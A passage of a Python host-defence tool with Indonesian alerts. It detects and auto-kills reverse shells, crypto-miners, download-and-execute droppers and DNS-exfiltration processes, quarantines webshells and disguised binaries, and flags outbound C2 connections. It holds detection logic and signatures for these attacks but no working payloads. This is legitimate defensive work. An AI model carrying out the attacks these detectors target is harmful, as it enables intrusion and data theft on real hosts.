        m_ppid = re.search(r"^PPid:\s*(\d+)", status_txt, re.MULTILINE)
        if m_ppid:
            info["ppid"] = m_ppid.group(1)
        m_uid = re.search(r"^Uid:\s*(\d+)", status_txt, re.MULTILINE)
        if m_uid:
            uid_i = int(m_uid.group(1))
            try:
                info["user"] = pwd.getpwuid(uid_i).pw_name
            except KeyError:
                info["user"] = f"uid:{uid_i}"
    except OSError:
        pass

    ppid = info["ppid"]
    if ppid.isdigit() and ppid != "0":
        pdir = Path(f"/proc/{ppid}")
        try:
            info["parent_comm"] = (pdir / "comm").read_text(encoding="utf-8", errors="replace").strip() or "-"
        except OSError:
            pass
        try:
            praw = (pdir / "cmdline").read_bytes()
            pcmd = " ".join(part.decode("utf-8", errors="replace") for part in praw.split(b"\x00") if part).strip()
            if pcmd:
                info["parent_cmdline"] = redact_sensitive_cmdline(pcmd)
        except OSError:
            pass

    cname = find_container_for_pid(pid_str)
    if cname:
        info["container_name"] = cname
        cdet = get_container_details(cname)
        info["container_ip"] = cdet.get("ip", "-")
        info["container_image"] = cdet.get("image", "-")

    info["sockets"] = get_pid_sockets(pid_str)
    return info


def collect_file_forensics(fpath: Path, web_containers: list[str] | None = None) -> dict[str, str]:
    """Collect file owner, permissions, mtime, owning service context, and recent web upload IP."""
    finfo: dict[str, str] = {
        "owner": "-",
        "mode": "-",
        "mtime": "-",
        "service": "-",
        "upload_ip": "",
        "upload_uri": "",
    }
    try:
        st = fpath.lstat()
        try:
            uname = pwd.getpwuid(st.st_uid).pw_name
        except KeyError:
            uname = str(st.st_uid)
        try:
            gname = grp.getgrgid(st.st_gid).gr_name
        except KeyError:
            gname = str(st.st_gid)
        finfo["owner"] = f"{uname}:{gname}"
        finfo["mode"] = oct(st.st_mode & 0o7777)[2:].zfill(4)
        finfo["mtime"] = datetime.fromtimestamp(st.st_mtime).strftime("%Y-%m-%d %H:%M:%S")
    except OSError:
        pass

    p_str = str(fpath)
    if p_str.startswith("/DATA/AppData/"):
        rel = p_str[len("/DATA/AppData/") :].split("/", 1)[0]
        finfo["service"] = f"AppData/{rel}"
    elif p_str.startswith("/var/www"):
        finfo["service"] = "Webroot (/var/www)"
    elif p_str.startswith(("/tmp/", "/dev/shm/", "/var/tmp/")):
        finfo["service"] = f"Temp ({Path(p_str).parent})"
    else:
        finfo["service"] = str(fpath.parent)

    # If file is inside a web/upload directory, correlate recent POST/PUT upload IP from Nginx logs
    if web_containers and (p_str.startswith("/var/www") or "upload" in p_str.lower()):
        for cname in web_containers[:2]:
            out = monitor._run_cmd(["docker", "logs", "--since", "5m", cname], timeout=4)
            if not out:
                continue
            for line in reversed(out.splitlines()):
                m = NGINX_LOG_RE.match(line.strip())
                if m and m.group("method") in ("POST", "PUT"):
                    finfo["upload_ip"] = m.group("ip")
                    finfo["upload_uri"] = m.group("uri")
                    break
            if finfo["upload_ip"]:
                break
    return finfo


def dispatch_alert(cfg: dict[str, Any], state: dict[str, Any], msg: str, dry_run: bool) -> bool:
    """Send Telegram alert and queue on failure so no security alert is ever silently dropped."""
    ok = monitor.send_telegram(cfg["bot_token"], cfg["chat_id"], msg, dry_run=dry_run)
    if not ok and not dry_run:
        queue: list[dict[str, Any]] = list(state.get("pending_alerts", []))
        queue.append({"ts": time.time(), "msg": msg})
        state["pending_alerts"] = queue[-25:]
    return ok


def flush_pending_alerts(cfg: dict[str, Any], state: dict[str, Any], dry_run: bool) -> int:
    """Retry any previously failed Telegram alerts queued in state."""
    queue: list[dict[str, Any]] = list(state.get("pending_alerts", []))
    if not queue:
        return 0
    if dry_run:
        return 0
    remaining: list[dict[str, Any]] = []
    sent = 0
    now_ts = time.time()
    for item in queue:
        # Drop stale alerts older than 24h
        if now_ts - float(item.get("ts", 0.0)) > 86400:
            continue
        raw_msg = str(item.get("msg", ""))
        retry_msg = f"⏱️ <i>[Terkirim ulang dari antrean]</i>\n{raw_msg}"
        if monitor.send_telegram(cfg["bot_token"], cfg["chat_id"], retry_msg, dry_run=False):
            sent += 1
            time.sleep(0.6)
        else:
            remaining.append(item)
    state["pending_alerts"] = remaining[-25:]
    return sent


# ==============================================================================
# 1. Runtime Process & RCE / Reverse Shell / Miner Auto-Kill
# ==============================================================================


def list_processes() -> list[dict[str, Any]]:
    out = monitor._run_cmd(["ps", "-eo", "pid,ppid,user,comm,args"], timeout=6)
    procs: list[dict[str, Any]] = []
    my_pid = str(os.getpid())
    for line in out.splitlines()[1:]:
        parts = line.strip().split(None, 4)
        if len(parts) < 4:
            continue
        pid, ppid, user, comm = parts[:4]
        args = parts[4] if len(parts) > 4 else comm
        if pid == my_pid or "security_watcher.py" in args or "test_security_watcher.py" in args:
            continue
        exe_path = ""
        try:
            exe_path = os.readlink(f"/proc/{pid}/exe")
        except OSError:
            pass
        procs.append(
            {
                "pid": pid,
                "ppid": ppid,
                "user": user,
                "comm": comm,
                "args": args,
                "exe": exe_path,
            }
        )
    return procs


def classify_process(proc: dict[str, Any], by_pid: dict[str, dict[str, Any]]) -> dict[str, Any] | None:
    raw_args = proc["args"]
    args = deobfuscate_command(raw_args)
    exe = proc.get("exe", "")
    comm = proc["comm"]

    for pat in ANTI_TAMPER_PATTERNS:
        if pat.search(args):
            return {
                "category": "ANTI-TAMPER / SELF-DEFENSE",
                "severity": "CRITICAL",
                "reason": "Percobaan melumpuhkan/menghapus sistem proteksi Guardian SOC atau cron keamanan!",
                "auto_kill": True,
                "proc": proc,
                "parent": by_pid.get(proc["ppid"]),
            }

    for pat in MINER_PATTERNS:
        if pat.search(args) or pat.search(exe):
            return {
                "category": "CRYPTO-MINER",
                "severity": "CRITICAL",
                "reason": "Proses cocok dengan signature crypto-miner ilegal",
                "auto_kill": True,
                "proc": proc,
                "parent": by_pid.get(proc["ppid"]),
            }

    for pat in REVSHELL_PATTERNS:
        if pat.search(args):
            return {
                "category": "REVERSE SHELL / RCE",
                "severity": "CRITICAL",
                "reason": "Command line teridentifikasi sebagai reverse shell aktif",
                "auto_kill": True,
                "proc": proc,
                "parent": by_pid.get(proc["ppid"]),
            }

    for pat in DROPPER_PATTERNS:
        if pat.search(args):
            return {
                "category": "DOWNLOAD-EXEC STAGER / DROPPER",
                "severity": "CRITICAL",
                "reason": "Terdeteksi payload download-and-execute / stager (termasuk teknik obfuscation)",
                "auto_kill": True,
                "proc": proc,
                "parent": by_pid.get(proc["ppid"]),
            }

    for pat in DNS_EXFIL_PATTERNS:
        m = pat.search(args)
        if m:
            dns_ip = m.group("dns_ip")
            if dns_ip not in SAFE_DNS_RESOLVERS and not monitor.is_trusted_ssh_ip(
                dns_ip, ["10.0.0.0/8", "172.16.0.0/12", "192.168.0.0/16", "100.64.0.0/10"]
            ):
                return {
                    "category": "DNS EXFILTRATION / C2 CALLBACK",
                    "severity": "CRITICAL",
                    "reason": f"Query DNS diarahkan langsung ke server IP asing ({dns_ip}) — indikasi DNS tunneling/callback RCE",
                    "auto_kill": True,
                    "proc": proc,
                    "parent": by_pid.get(proc["ppid"]),
                }

    exe_low = exe.lower()
    if exe_low.startswith(("/tmp/", "/dev/shm/", "/var/tmp/", "memfd:")):
        if not any(kw in exe_low or kw in args.lower() for kw in SAFE_TMP_EXE_KEYWORDS):
            return {
                "category": "BINARY ILEGAL (/TMP · MEMFD)",
                "severity": "CRITICAL",
                "reason": f"Binary dieksekusi langsung dari lokasi terlarang ({exe})",
                "auto_kill": True,
                "proc": proc,
                "parent": by_pid.get(proc["ppid"]),
            }

    parent = by_pid.get(proc["ppid"])
    if parent and parent["comm"] in WEB_PARENT_COMMS and comm in SUSPICIOUS_WEB_CHILDREN:
        return {
            "category": "WEB RCE (SHELL SPAWN)",
            "severity": "CRITICAL",
            "reason": f"Layanan web ({parent['comm']} PID {parent['pid']}) menjalankan shell/downloader ({comm})",
            "auto_kill": False,
            "proc": proc,
            "parent": parent,
        }

    return None


def find_container_for_pid(pid_str: str) -> str | None:
    """Resolve a host PID to its Docker container name via /proc/<pid>/cgroup (if containerized)."""
    try:
        cgroup = Path(f"/proc/{pid_str}/cgroup").read_text(encoding="utf-8", errors="replace")
    except OSError:
        return None
    m = re.search(r"(?:docker[-/]|containers/|cri-containerd-)([0-9a-f]{12,64})", cgroup)
    if not m:
        return None
    cid_prefix = m.group(1)[:12]
    out = monitor._run_cmd(["docker", "ps", "--no-trunc", "--format", "{{.ID}}\t{{.Names}}"], timeout=6)
    for line in out.splitlines():
        parts = line.strip().split("\t", 1)
        if len(parts) == 2 and parts[0].startswith(cid_prefix):
            return parts[1]
    return None


def pause_docker_container(container_name: str) -> tuple[bool, str]:
    """Safely freeze ONLY a single compromised container (respects protected list, never locks down host)."""
    return soc_engine.safe_contain_container(container_name, isolate_network=False)


def try_kill_process(pid_str: str) -> tuple[bool, str, str | None]:
    """DFIR kill: SIGSTOP (freeze in RAM) -> SIGKILL; if containerized/permission-denied, safely pause container."""
    container_name = find_container_for_pid(pid_str)
    froze = False
    try:
        pid_i = int(pid_str)
        if pid_i > 1 and pid_i != os.getpid():
            try:
                os.kill(pid_i, signal.SIGSTOP)
                froze = True
            except OSError:
                pass
            os.kill(pid_i, signal.SIGKILL)
        prefix = "SIGSTOP→" if froze else ""
        if container_name:
            ok_p, p_msg = pause_docker_container(container_name)
            if ok_p:
                return True, f"{prefix}AUTO-KILLED + {p_msg}", container_name
        return True, f"{prefix}AUTO-KILLED (SIGKILL) ✅", container_name
    except ProcessLookupError:
        return True, "Proses sudah berhenti", container_name
    except PermissionError:
        if container_name:
            ok_p, p_msg = pause_docker_container(container_name)
            return ok_p, p_msg, container_name
        return False, "Butuh root (manual kill)", None
    except Exception as exc:
        return False, f"Gagal kill ({type(exc).__name__})", container_name


def format_process_alert(
    hostname: str,
    finding: dict[str, Any],
    action_status: str,
    container_name: str | None = None,
    forensics: dict[str, Any] | None = None,
    simulated: bool = False,
) -> str:
    p = finding["proc"]
    f = forensics or {}
    parent = finding.get("parent")
    parent_lbl = f"{parent['comm']} ({parent['pid']})" if parent else f"{f.get('parent_comm', 'PID')} ({p['ppid']})"
    c_name = container_name or f.get("container_name") or ""
    c_ip = f.get("container_ip") or ""
    source_lbl = f"Docker: {c_name} ({c_ip})" if (c_name and c_ip and c_ip != "-") else (f"Docker: {c_name}" if c_name else "Host OS")
    mitigated = ("AUTO-KILLED" in action_status) or ("CONTAINER PAUSED" in action_status)
    icon = "🛡️" if mitigated else "🆘"
    badge = f"{finding.get('severity', 'CRITICAL')} · AUTO-MITIGATED" if mitigated else "CRITICAL · ACTION NEEDED"
    title = f"PROSES BERBAHAYA: {finding['category']}"

    box = [
        f"PID / User : {p['pid']} ({p['user']})",
        f"Sumber     : {monitor.trunc(source_lbl, 26)}",
        f"Induk      : {monitor.trunc(parent_lbl, 26)}",
        f"Proses     : {monitor.trunc(p['comm'], 26)}",
        f"Binary     : {monitor.trunc(p.get('exe') or f.get('exe') or '-', 26)}",
        f"Mitigasi   : {monitor.trunc(action_status, 26)}",
    ]
    if f.get("cwd") and f["cwd"] != "-":
        box.append(f"Workdir    : {monitor.trunc(f['cwd'], 26)}")
    if f.get("sockets"):
        box.append(f"Socket     : {monitor.trunc(f['sockets'][0], 26)}")
    safe_cmd = redact_sensitive_cmdline(p.get("args") or f.get("cmdline") or "-")
    lines = soc_header(icon, badge, title, hostname, simulated=simulated)
    lines.extend(
        [
            "<pre>" + html.escape("\n".join(box)) + "</pre>",
            "",
            f"🔍 <b>Analisa:</b> {html.escape(finding['reason'])}",
            f"💻 <b>Command:</b>\n<code>{html.escape(monitor.trunc(safe_cmd, 260))}</code>",
        ]
    )
    if f.get("parent_cmdline") and f["parent_cmdline"] != "-":
        lines.append(f"🧬 <b>Parent Cmd:</b> <code>{html.escape(monitor.trunc(f['parent_cmdline'], 140))}</code>")
    if mitigated:
        lines.extend(
            [
                "",
                "✅ <b>Status:</b> Ancaman telah dihentikan/dibekukan otomatis tanpa menunggu intervensi manual.",
            ]
        )
        if c_name and "PAUSED" in action_status:
            lines.extend(
                [
                    "⚡ <b>Audit / Unpause Container</b>",
                    f"<pre>docker logs --tail 50 {html.escape(c_name)}\ndocker unpause {html.escape(c_name)}</pre>",
                ]
            )
        else:
            lines.extend(
                [
                    "⚡ <b>Audit Lanjutan</b>",
                    "<pre>ss -tunap | grep ESTABLISHED\nlast -n 5</pre>",
                ]
            )
    else:
        lines.extend(
            [
                "",
                "⚡ <b>Tindakan Cepat</b>",
                f"<pre>sudo kill -9 {html.escape(p['pid'])}\nps -ef | grep {html.escape(p['ppid'])}</pre>",
            ]
        )
    return "\n".join(lines)


def check_processes(cfg: dict[str, Any], state: dict[str, Any], dry_run: bool) -> list[str]:
    alerts: list[str] = []
    procs = list_processes()
    by_pid = {p["pid"]: p for p in procs}
    now_ts = time.time()
    alerted: dict[str, float] = {
        k: ts for k, ts in state.get("alerted_pids", {}).items() if now_ts - ts < 3600
    }
    store = _get_soc_store()
    policies = get_active_policies(store)
    allowed_containers = {r["value"] for r in (policies.get("ALLOW") or {}).get("container", [])}

    for proc in procs:
        pol_decision, pol_finding = match_process_policy(proc, by_pid, policies, store=store)
        if pol_decision == "BLOCK" and pol_finding is not None:
            finding = pol_finding
        elif pol_decision == "ALLOW":
            continue
        else:
            finding = classify_process(proc, by_pid)
        if not finding:
            continue
        key = f"{proc['pid']}:{proc['comm']}:{finding['category']}"
        if key in alerted:
            continue

        # Collect full forensic evidence & volatile RAM snapshot BEFORE killing the PID
        forensics = collect_pid_forensics(proc["pid"])
        if pol_decision != "BLOCK" and forensics.get("container_name") in allowed_containers and finding.get("severity") != "CRITICAL":
            continue
        cid = soc_engine.generate_case_id()
        bdir = soc_engine.INCIDENTS_DIR / cid
        vol_art: dict[str, Any] = {}
        if not dry_run:
            try:
                bdir.mkdir(parents=True, exist_ok=True)
                vol_art = soc_engine.capture_volatile_proc_artifacts(proc["pid"], bdir)
            except Exception:
                vol_art = {}

        action_status = "Alert Only"
        container_name: str | None = forensics.get("container_name") or None
        if finding["auto_kill"] and cfg["auto_mitigate"] and not dry_run:
            _, action_status, killed_c = try_kill_process(proc["pid"])
            if killed_c:
                container_name = killed_c
            exe = proc.get("exe", "")
            if exe.startswith(("/tmp/", "/dev/shm/", "/var/tmp/")) and Path(exe).is_file():
                try:
                    os.chmod(exe, 0o000)
                except OSError:
                    pass
        elif finding["auto_kill"] and cfg["auto_mitigate"] and dry_run:
            action_status = "Akan AUTO-KILL / PAUSE (dry-run)"

        msg = format_process_alert(
            cfg["hostname"], finding, action_status, container_name=container_name, forensics=forensics
        )
        msg = _record_storyline_and_decorate(
            msg,
            dry_run=dry_run,
            case_id=cid,
            bundle_dir=bdir,
            severity=finding.get("severity", "CRITICAL"),
            category=finding["category"],
            title=f"Proses Berbahaya: {finding['category']} ({proc['comm']})",
            mitigation_status=action_status,
            container_name=container_name or "",
            container_ip=forensics.get("container_ip", ""),
            pid=proc["pid"],
            user_name=proc["user"],
            cmdline=proc.get("args", ""),
            reason=finding["reason"],
            volatile_artifacts=vol_art,
            correlated_logs=soc_engine.correlate_recent_logs(
                container_name=container_name or "", web_containers=cfg.get("web_containers")
            )
            if not dry_run
            else {},
        )
        dispatch_alert(cfg, state, msg, dry_run=dry_run)
        alerts.append(msg)
        alerted[key] = now_ts

    if not dry_run:
        state["alerted_pids"] = alerted
    return alerts


# ==============================================================================
# 2. File / Webshell / Backdoor Auto-Quarantine
# ==============================================================================


def inspect_file_for_threat(path: Path, max_bytes: int = 5 * 1024 * 1024) -> tuple[str, str] | None:
    name = path.name
    lower_name = name.lower()
    suffix = path.suffix.lower()

    if DOUBLE_EXT_RE.search(lower_name):
        return "DOUBLE-EXTENSION BACKDOOR", f"Nama file memakai trik ekstensi ganda ({name})"

    if suffix in DANGEROUS_EXTENSIONS:
        return "EKSTENSI BERBAHAYA", f"Ekstensi terlarang ({suffix}) muncul di folder pantauan"

    try:
        st = path.stat()
    except OSError:
        return None
    if st.st_size == 0 or st.st_size > max_bytes:
        return None

    try:
        with open(path, "rb") as fh:
            head = fh.read(4096)
    except OSError:
        return None

    p_str = str(path)
    if head.startswith(b"\x7fELF") and p_str.startswith(("/tmp/", "/dev/shm/", "/var/tmp/")):
        if not any(kw in p_str.lower() for kw in SAFE_TMP_EXE_KEYWORDS):
            return "BINARY ELF DI /TMP", "Binary executable Linux (ELF) baru terdeteksi di folder temp"

    if suffix in POLYGLOT_CHECK_EXTS:
        if head.startswith(b"MZ\x90\x00"):
            return "FILE PALSU (EXE TERSEMBUNYI)", f"Header Windows EXE (MZ) disamarkan sebagai {suffix}"
        if head.startswith(b"\x7fELF"):
            return "FILE PALSU (ELF TERSEMBUNYI)", f"Header Linux ELF disamarkan sebagai {suffix}"
        if re.search(rb"<\?php|<\?=\s*\$", head, re.IGNORECASE):
            return "FILE PALSU (PHP DI DOKUMEN)", f"Payload PHP terdeteksi di dalam file {suffix}"

    if suffix in TEXT_SCAN_EXTS or head.startswith(b"<?php") or head.startswith(b"#!"):
        try:
            content = path.read_bytes()[: min(st.st_size, 512 * 1024)]
        except OSError:
            return None
        for label, pat in WEBSHELL_CONTENT_PATTERNS:
            if pat.search(content):
                return "SIGNATURE WEBSHELL / RCE", label

    return None


def quarantine_file(path: Path, quarantine_dir: Path, reason: str) -> tuple[bool, str, str, str]:
    """Safely quarantine a file: chmod 000 + move to quarantine_dir + manifest.jsonl."""
    file_sha = "-"
    try:
        file_sha = sha256_path(path)
        quarantine_dir.mkdir(parents=True, exist_ok=True)
        os.chmod(quarantine_dir, 0o700)
        ts = datetime.now().astimezone().strftime("%Y%m%d_%H%M%S")
        safe_name = re.sub(r"[^a-zA-Z0-9._-]", "_", path.name)
        dest = quarantine_dir / f"{ts}_{safe_name}.quarantined"
        shutil.move(str(path), str(dest))
        os.chmod(dest, 0o000)

        manifest = quarantine_dir / "manifest.jsonl"
        entry = {
            "ts": monitor.now_short_str(),
            "original_path": str(path),
            "quarantine_path": str(dest),
            "sha256": file_sha,
            "reason": reason,
        }
        with open(manifest, "a", encoding="utf-8") as mf:
            mf.write(json.dumps(entry) + "\n")
        os.chmod(manifest, 0o600)
        return True, "AUTO-KARANTINA ✅", str(dest), file_sha
    except PermissionError:
        return False, "Butuh root (chmod manual)", str(path), file_sha
    except Exception as exc:
        return False, f"Gagal ({type(exc).__name__})", str(path), file_sha


def format_file_threat_alert(
    hostname: str,
    file_path: str,
    file_size_str: str,
    file_sha256: str,
    threat_type: str,
    detail: str,
    action_status: str,
    quarantined_path: str | None = None,
    file_forensics: dict[str, str] | None = None,
    simulated: bool = False,
) -> str:
    ff = file_forensics or {}
    is_q = "AUTO-KARANTINA" in action_status
    icon = "🛡️" if is_q else "🚨"
    badge = "HIGH · AUTO-QUARANTINED" if is_q else "CRITICAL · MANUAL ACTION"
    title = f"FILE BACKDOOR: {threat_type}"

    box = [
        f"Nama File : {monitor.trunc(Path(file_path).name, 25)}",
        f"Ukuran    : {file_size_str}",
        f"SHA-256   : {file_sha256[:16]}…",
        f"Mitigasi  : {monitor.trunc(action_status, 25)}",
    ]
    if ff.get("owner") and ff["owner"] != "-":
        box.append(f"Pemilik   : {monitor.trunc(ff['owner'] + ' (' + ff.get('mode', '-') + ')', 25)}")
    if ff.get("service") and ff["service"] != "-":
        box.append(f"Layanan   : {monitor.trunc(ff['service'], 25)}")
    if ff.get("mtime") and ff["mtime"] != "-":
        box.append(f"Diubah    : {ff['mtime']}")
    if ff.get("upload_ip"):
        box.append(f"IP Upload : {monitor.trunc(ff['upload_ip'], 25)}")

    lines = soc_header(icon, badge, title, hostname, simulated=simulated)
    lines.extend(
        [
            "<pre>" + html.escape("\n".join(box)) + "</pre>",
            "",
            f"📂 <b>Lokasi Asal:</b> <code>{html.escape(file_path)}</code>",
            f"🔍 <b>Indikasi:</b> {html.escape(detail)}",
        ]
    )
    if ff.get("upload_uri"):
        lines.append(f"🌐 <b>URI Upload Terkait:</b> <code>{html.escape(monitor.trunc(ff['upload_uri'], 120))}</code>")
    if is_q and quarantined_path:
        lines.extend(
            [
                f"🔒 <b>Karantina:</b> <code>{html.escape(quarantined_path)}</code>",
                "ℹ️ File sudah dilumpuhkan (<code>chmod 000</code>), tidak dihapus permanen agar aman diaudit/dipulihkan.",
            ]
        )
    else:
        lines.extend(
            [
                "",
                "⚡ <b>Karantina Cepat</b>",
                f"<pre>sudo chmod 000 {html.escape(file_path)}\nhead -n 20 {html.escape(file_path)}</pre>",
            ]
        )
    return "\n".join(lines)


def _iter_watch_files(watch_dirs: list[Path]) -> list[Path]:
    found: list[Path] = []
    # Also scan top-level $HOME and ~/.local/bin (depth 1) for dropped attacker payloads
    home_top = Path.home()
    for shallow_dir in [home_top, home_top / ".local" / "bin"]:
        if shallow_dir.is_dir():
            try:
                for item in shallow_dir.iterdir():
                    if item.is_file() and not item.is_symlink():
                        found.append(item)
            except OSError:
                pass

    for watch_root in watch_dirs:
        if not watch_root.is_dir():
            continue
        for root, dirs, files in os.walk(watch_root):
            dirs[:] = [
                d for d in dirs if d not in SKIP_DIR_NAMES and not d.startswith(SKIP_DIR_PREFIXES)
            ]
            for fname in files:
                fpath = Path(root) / fname
                if not fpath.is_symlink():
                    found.append(fpath)
    return found


def check_files(cfg: dict[str, Any], state: dict[str, Any], dry_run: bool) -> list[str]:
    alerts: list[str] = []
    known: dict[str, int] = dict(state.get("known_files", {}))
    alerted_files: dict[str, float] = dict(state.get("alerted_files", {}))
    initialized = bool(state.get("initialized", False))
    now_ts = time.time()
    seen_now: set[str] = set()
    store = _get_soc_store()
    policies = get_active_policies(store)
    has_sha_policies = bool((policies.get("BLOCK") or {}).get("sha256") or (policies.get("ALLOW") or {}).get("sha256"))

    for fpath in _iter_watch_files(cfg["watch_dirs"]):
        p_str = str(fpath)
        try:
            st = fpath.lstat()
        except OSError:
            continue
        if not os.path.isfile(fpath) or os.path.islink(fpath):
            continue
        seen_now.add(p_str)
        mtime_ns = st.st_mtime_ns

        if initialized and known.get(p_str) == mtime_ns:
            continue
        known[p_str] = mtime_ns

        file_sha = ""
        if has_sha_policies and st.st_size <= cfg["max_file_scan_bytes"]:
            try:
                file_sha = sha256_path(fpath)
            except OSError:
                file_sha = ""

        pol_decision, pol_reason = match_file_policy(fpath, file_sha, policies, store=store)
        if pol_decision == "BLOCK":
            threat: tuple[str, str] | None = ("ANALYST BLOCKLIST MATCH", pol_reason)
        elif pol_decision == "ALLOW":
            continue
        else:
            threat = inspect_file_for_threat(fpath, max_bytes=cfg["max_file_scan_bytes"])
        if not threat:
            continue

        threat_type, detail = threat
        if now_ts - alerted_files.get(p_str, 0.0) < 3600:
            continue

        size_str = fmt_size(st.st_size)
        if not file_sha:
            file_sha = "-"
            try:
                file_sha = sha256_path(fpath)
            except OSError:
                pass
            # Re-check SHA-256 exclusion/block if we just computed it now
            if file_sha != "-":
                p2, r2 = match_file_policy(fpath, file_sha, policies, store=store)
                if p2 == "ALLOW":
                    continue
                if p2 == "BLOCK":
                    threat_type, detail = "ANALYST BLOCKLIST MATCH", r2

        file_forensics = collect_file_forensics(fpath, web_containers=cfg.get("web_containers"))

        action_status = "Alert Only"
        q_path: str | None = None
        if cfg["auto_mitigate"] and not dry_run:
            ok_q, action_status, q_dest, file_sha = quarantine_file(fpath, cfg["quarantine_dir"], detail)
            if ok_q:
                q_path = q_dest
                known.pop(p_str, None)
        elif cfg["auto_mitigate"] and dry_run:
            action_status = "Akan AUTO-KARANTINA (dry-run)"

        msg = format_file_threat_alert(
            cfg["hostname"],
            p_str,
            size_str,
            file_sha,
            threat_type,
            detail,
            action_status,
            q_path,
            file_forensics=file_forensics,
        )
        msg = _record_storyline_and_decorate(
            msg,
            dry_run=dry_run,
            severity="HIGH" if "AUTO-KARANTINA" in action_status else "CRITICAL",
            category="WEBSHELL / BACKDOOR",
            title=f"File Backdoor: {threat_type} ({Path(p_str).name})",
            mitigation_status=action_status,
            source_ip=file_forensics.get("upload_ip", ""),
            user_name=file_forensics.get("owner", ""),
            cmdline=p_str,
            reason=f"{detail} | SHA256={file_sha[:24]} | Karantina={q_path or '-'}",
            correlated_logs=soc_engine.correlate_recent_logs(
                source_ip=file_forensics.get("upload_ip", ""), web_containers=cfg.get("web_containers")
            )
            if not dry_run
            else {},
        )
        dispatch_alert(cfg, state, msg, dry_run=dry_run)
        alerts.append(msg)
        alerted_files[p_str] = now_ts

    if not dry_run:
        state["known_files"] = {k: v for k, v in known.items() if k in seen_now}
        state["alerted_files"] = {k: ts for k, ts in alerted_files.items() if now_ts - ts < 86400}
    return alerts


# ==============================================================================
# 3. Network C2 Outbound & Rogue Listening Port Detector
# ==============================================================================


def get_listening_tcp_ports() -> list[int]:
    out = monitor._run_cmd(["ss", "-tlnH"], timeout=6)
    ports: set[int] = set()
    for line in out.splitlines():
        parts = line.split()
        if len(parts) < 4:
            continue
        local = parts[3]
        # Skip ephemeral localhost-only ports (e.g. agy/vscode dynamic IPC on 127.0.0.1)
        if local.startswith(("127.", "[::1]")):
            continue
        if ":" in local:
            p_str = local.rsplit(":", 1)[1]
            if p_str.isdigit():
                ports.add(int(p_str))
    return sorted(ports)


def parse_docker_published_ports(docker_ps_output: str) -> dict[int, dict[str, str]]:
    """Parse `docker ps --format '{{.Names}}\\t{{.Image}}\\t{{.Ports}}'` into host_port -> container metadata."""
    port_map: dict[int, dict[str, str]] = {}
    for line in docker_ps_output.splitlines():
        parts = line.split("\t")
        if len(parts) < 3:
            continue
        cname, cimg, ports_str = parts[0].strip(), parts[1].strip(), parts[2].strip()
        if not cname or not ports_str:
            continue
        for token in ports_str.split(","):
            m = re.search(r":(\d+)(?:-(\d+))?->(\d+)(?:/(tcp|udp))?", token.strip())
            if not m:
                continue
            proto = (m.group(4) or "tcp").lower()
            if proto != "tcp":
                continue
            p_start = int(m.group(1))
            p_end = int(m.group(2)) if m.group(2) else p_start
            for p_i in range(p_start, min(p_end, p_start + 32) + 1):
                port_map.setdefault(
                    p_i,
                    {
                        "container_name": cname,
                        "image": cimg,
                        "target_port": m.group(3),
                    },
                )
    return port_map


def get_docker_published_ports_map() -> dict[int, dict[str, str]]:
    out = monitor._run_cmd(["docker", "ps", "--format", "{{.Names}}\t{{.Image}}\t{{.Ports}}"], timeout=6)
    return parse_docker_published_ports(out) if out else {}


def get_listening_port_owners(ports: list[int]) -> dict[int, dict[str, str]]:
    """Resolve bind address, PID, process, Docker container owner, and cmdline for newly opened TCP ports."""
    if not ports:
        return {}
    port_set = set(ports)
    out = monitor._run_cmd(["ss", "-tlnpH"], timeout=6)
    docker_ports: dict[int, dict[str, str]] | None = None
    owners: dict[int, dict[str, str]] = {}
    for line in out.splitlines():
        parts = line.split(None, 5)
        if len(parts) < 4:
            continue
        local = parts[3]
        if local.startswith(("127.", "[::1]")) or ":" not in local:
            continue
        p_str = local.rsplit(":", 1)[1]
        if not p_str.isdigit():
            continue
        port_i = int(p_str)
        if port_i not in port_set or port_i in owners:
            continue
        proc_col = parts[5] if len(parts) > 5 else (parts[4] if len(parts) > 4 else "")
        m_proc = re.search(r'\(\("([^"]+)",pid=(\d+)', proc_col)
        comm = m_proc.group(1) if m_proc else "unknown"
        pid = m_proc.group(2) if m_proc else "-"
        f = collect_pid_forensics(pid) if pid.isdigit() else {}
        c_name = f.get("container_name", "")
        c_ip = f.get("container_ip", "")
        cmdline = f.get("cmdline", "-")

        # Non-root ss cannot see root-owned docker-proxy PIDs -> correlate cleanly with `docker ps`!
        if not c_name and comm in ("unknown", "docker-proxy"):
            if docker_ports is None:
                docker_ports = get_docker_published_ports_map()
            d_info = docker_ports.get(port_i)
            if d_info:
                c_name = d_info["container_name"]
                cdet = get_container_details(c_name)
                c_ip = cdet.get("ip", "-")
                if comm == "unknown":
                    comm = "docker-proxy"
                if cmdline == "-":
                    cmdline = f"docker-proxy -> {c_name} ({d_info['image']}) [:{port_i}->{d_info['target_port']}/tcp]"

        owners[port_i] = {
            "local": local,
            "comm": comm,
            "pid": pid,
            "user": f.get("user", "-"),
            "cmdline": cmdline,
            "container_name": c_name,
            "container_ip": c_ip,
        }
    return owners


def inspect_outbound_c2_sockets(
    policies: dict[str, dict[str, list[dict[str, Any]]]] | None = None,
    store: soc_engine.SocStore | None = None,
) -> list[dict[str, Any]]:
    """Detect active outbound TCP connections from shells/interpreters, to known C2 ports, or to Local Blocklist IPs."""
    out = monitor._run_cmd(["ss", "-tnpH", "state", "established"], timeout=6)
    findings: list[dict[str, Any]] = []
    forensics_cache: dict[str, dict[str, Any]] = {}
    pol = policies or {"BLOCK": {}, "ALLOW": {}}
    blocked_ips = {r["value"]: r for r in (pol.get("BLOCK") or {}).get("ip", [])}
    allowed_ips = {r["value"] for r in (pol.get("ALLOW") or {}).get("ip", [])}

    for line in out.splitlines():
        parts = line.split(None, 4)
        if len(parts) < 4:
            continue
        local, remote = parts[2], parts[3]
        proc_col = parts[4] if len(parts) > 4 else ""
        if ":" not in remote:
            continue
        r_ip, r_port_s = remote.rsplit(":", 1)
        r_ip_clean = r_ip.strip("[]")
        if not r_port_s.isdigit():
            continue
        r_port = int(r_port_s)

        # Ignore localhost & Tailscale internal traffic
        if monitor.is_trusted_ssh_ip(r_ip_clean, ["127.0.0.0/8", "::1/128", "100.64.0.0/10"]):
            continue

        m_proc = re.search(r'\(\("([^"]+)",pid=(\d+)', proc_col)
        comm = m_proc.group(1) if m_proc else "unknown"
        pid = m_proc.group(2) if m_proc else "-"

        blk_ip_rule = blocked_ips.get(r_ip_clean)
        is_c2_port = r_port in KNOWN_C2_PORTS
        is_strict_shell = comm in STRICT_SHELL_OUTBOUND_COMMS
        is_interpreter = comm in INTERPRETER_OUTBOUND_COMMS
        if not (blk_ip_rule or is_c2_port or is_strict_shell or is_interpreter):
            continue
